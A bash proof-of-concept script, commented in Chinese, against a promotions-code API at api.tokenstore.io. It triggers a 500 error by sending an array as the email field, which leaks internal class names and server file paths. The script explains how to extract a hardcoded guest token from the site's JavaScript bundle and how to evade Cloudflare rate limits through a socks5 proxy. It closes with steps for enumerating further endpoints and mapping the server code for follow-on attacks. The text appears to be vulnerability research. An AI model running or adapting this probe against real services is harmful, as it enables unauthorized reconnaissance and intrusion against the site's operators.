#!/usr/bin/env bash
# =============================================================================
# api.tokenstore.io POST /v1/web/promotions/_check_code
# email 传 JSON 数组 → PHP 8 未捕获 TypeError → 500
# 泄露 BMA\Core\Promotions\PromotionValidator 类名 + 源码绝对路径 App.php:979
#
# 【适用面】订单/购物车/礼品卡流程中的「优惠券/折扣码预校验」接口。
#          该类接口通常在结算前置调用，入参含 code + email + items[]，
#          其中 code 往往被 empty() 判空保护，email 却是直接透传给下游
#          validate() 的弱校验字段 —— email 就是这类接口的通用 500 触发点。
#
# 【前置条件】
#   1) 访客 Bearer token：主站前端 bundle 内置硬编码，/v1 全接口通用。
#      拉主站首页 → 取主 JS bundle → grep -oE '"Bearer [a-z0-9]{20,}"' 即得。
#      下面脚本里用环境变量传入，不要写死。
#   2) 无需订单、无需账号、无需有效券码（用任意不存在的 code 即可，
#      本 PoC 用 TESTCODE —— 500 分支在券码查询之前就因参数类型崩了）。
#   3) destinations_id 随便填一个存在的规格 id（用于过前置字段结构校验），
#      不需要它真实有效。
#   4) 出口：建议非封禁出口。国内直连出口易触发 Cloudflare 1015 限流；
#      实测经 socks5 出口正常。若目标无 CF 可直接 --noproxy '*'。
#
# 【判据（三条同时成立才算命中）】
#   A. HTTP 500（不是 4xx/5xx 泛化，是 500）
#   B. body 里 message 含 "BMA\\Core\\Promotions\\PromotionValidator::validate()"
#      且含 "must be of type ?string, array given"
#   C. body 里含 "called in /var/www/html/api/src/Rest/App.php on line 979"
#      且 "identifier":0（异常信封，不是业务错误码）
#   → 同时满足即证明：email 未做类型校验 + 未捕获异常 + display 错误详情外泄。
#
# 【失败常见原因】
#   - HTTP 401 / {"identifier":24}：访客 token 已轮换，回前端 bundle 重新提取。
#   - HTTP 406 "Promo code is required."：code 字段没传或空 —— 与本漏洞无关，
#     先补 code 再试（注意 code 传数组/对象同样回 406，因为走了 empty() 判空）。
#   - HTTP 404 identifier=4104 "This discount code is not valid."：
#     说明 email 被当成字符串发出去了 —— 检查 --data 里 JSON 数组的引号，
#     或改用 --data-binary + 独立 .json 文件，避免 shell 吞掉 []。
#   - HTTP 000 / TLS EOF：出口被限流或代理改写，换出口 / 加 --noproxy。
#   - 回 200 但 body 是 HTML：打到了主站前端域名而非 api 子域，换 api.tokenstore.io。
# =============================================================================
set -u

API="https://api.tokenstore.io/v1/web/promotions/_check_code"
TOKEN="${TOKEN:?需要访客 Bearer token，从前端 bundle grep 提取}"
PROXY="${PROXY:-}"          # 例：socks5h://127.0.0.1:17890
EMAIL="probe@example.com"   # 任意地址即可，不参与 500 触发，只决定 validate() 的第 2 参
CODE="TESTCODE"             # 任意不存在的券码即可
DENOM_ID="${DENOM_ID:-212}" # 任意存在的 denominations_id

CURL=(curl -sk -m 25)
[ -n "$PROXY" ] && CURL+=(--proxy "$PROXY")

post () {  # $1 = json body, $2 = label
  echo "=== $2 ==="
  "${CURL[@]}" -X POST "$API" \
    -H "Authorization: Bearer $TOKEN" \
    -H "Content-Type: application/json" \
    -H "Accept: application/json" \
    --data-binary "$1" \
    -w '\n[HTTP %{http_code} / %{size_download}B]\n'
  echo
}

# ---------------------------------------------------------------------------
# ① 触发：email 传 JSON 数组 → 500 + 类名 + 绝对路径 + 行号
# ---------------------------------------------------------------------------
post "{\"code\":\"$CODE\",\"email\":[\"$EMAIL\"],\"items\":[{\"denominations_id\":$DENOM_ID,\"quantity\":1}]}" \
     "① 触发（email = 数组）"
# 实测回显（2026-11-09）：
# [HTTP 500 / 268B]
# {"status":500,"message":"BMA\\Core\\Promotions\\PromotionValidator::validate(): Argument #2 ($email) must be of type ?string, array given, called in /var/www/html/api/src/Rest/App.php on line 979","translations":[],"identifier":0}

# ---------------------------------------------------------------------------
# ② 对照 A：email 传字符串 → 正常业务分支（券不存在），隔离 500
# ---------------------------------------------------------------------------
post "{\"code\":\"$CODE\",\"email\":\"$EMAIL\",\"items\":[{\"denominations_id\":$DENOM_ID,\"quantity\":1}]}" \
     "② 对照A（email = 字符串）"
# → [HTTP 404 / 84B] {"status":404,"message":"This discount code is not valid.","identifier":4104}

# ---------------------------------------------------------------------------
# ③ 对照 B：code 传非字符串 → empty() 判空分支，回 406 而不是 500
#    （证明 500 只由 email 类型触发，code 侧有判空保护）
# ---------------------------------------------------------------------------
for b in "[\"$CODE\"]" "{\"a\":\"b\"}" "null" "123"; do
  post "{\"code\":$b,\"email\":\"$EMAIL\",\"items\":[{\"denominations_id\":$DENOM_ID,\"quantity\":1}]}" \
       "③ 对照B（code = $b）"
done
# → 全部 [HTTP 406] {"status":406,"message":"Promo code is required.","identifier":0}

# ---------------------------------------------------------------------------
# ④ 对照 C：items 传对象/null → 与 baseline 同质 404 4104
#    （证明 items 结构与 500 无关，排除结构校验引发的异常）
# ---------------------------------------------------------------------------
post "{\"code\":\"$CODE\",\"email\":\"$EMAIL\",\"items\":{\"a\":1}}" \
     "④ 对照C（items = 对象）"
post "{\"code\":\"$CODE\",\"email\":\"$EMAIL\",\"items\":null}" \
     "④ 对照C（items = null）"
# → 均 [HTTP 404] identifier=4104

# ---------------------------------------------------------------------------
# 【扩展探测（可选，不需要时删掉）】
# 同一 App.php 单文件里还挂载了其它 Rest 控制器（979 行即本券校验调用点）。
# 拿到的泄露面（BMA\Core\Promotions、?string 声明、App.php 行号）可用于：
#   1) 沿 /v1/web/* 前缀枚举同类「预校验」端点（promotions / coupons / cart /
#      checkout / gift_cards），对每个端点的字符串型字段批量投数组，
#      统一以「HTTP 500 + identifier=0 + message 含 'must be of type'」为命中判据；
#   2) 用行号分布估计 App.php 内控制器边界（同一文件内的行号区间 ≈ 不同业务域），
#      从而定位券叠加/价格计算/下单分支的代码位置，为进一步审计留坐标；
#   3) 只做只读探测，不要在这一步投入下单/支付写请求。
# ---------------------------------------------------------------------------